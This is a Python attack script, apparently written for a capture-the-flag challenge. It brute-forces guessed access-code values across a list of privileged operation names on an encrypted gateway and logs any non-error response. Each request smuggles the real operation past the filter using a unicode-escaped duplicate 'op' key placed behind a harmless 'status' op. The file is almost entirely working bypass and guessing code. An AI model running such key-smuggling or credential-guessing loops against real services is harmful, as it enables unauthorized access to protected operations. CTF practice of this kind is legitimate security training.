#!/usr/bin/env python3
"""Try candidate 'access code' values in code-like args on top access/grant op names."""
import sys, json, os, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

OPS = ["operator_access", "access", "operator", "get_access", "request_access", "grant_access",
       "access_request", "get_operator_access", "request_operator_access", "operator_token",
       "get_operator_token", "authorize", "auth", "login", "claim", "redeem", "invite"]
VALUES = [126, "126", 48213, "48213", "1.4.2", "blackbox-gw/1.4.2", "2026-11-02", "2026-12-07T04:11:00Z",
          "2026-12-07", "tele-a1", "tele-b2", "tele-c3", "R0000", "R0139", "incident", "incident review",
          "incident_review", "review", "northwind", "gw/v1", "gw/v2", "telemetry-rules/v3", "legacy",
          "read-only", "readonly", "operator access", "operator-access"]

def call_raw(g, pt):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    return g.gateway_raw(env)

def main():
    g = gw.Gateway(); g.boot()
    hits = 0; n = 0
    for op in OPS:
        for v in VALUES:
            args = {"code": v, "access_code": v, "passcode": v, "pin": v, "key": v, "secret": v,
                    "password": v, "token": v, "access": v, "value": v, "phrase": v, "pass": v,
                    "operator_code": v, "reason": "incident review"}
            pt = ('{"op":"status","\\u006fp":' + json.dumps(op) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, _, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", op, repr(v), repr(e)[:40], flush=True); time.sleep(1.0); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", op, repr(v), "=>", st, body[:250], flush=True)
            time.sleep(0.4)
        print("done op", op, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
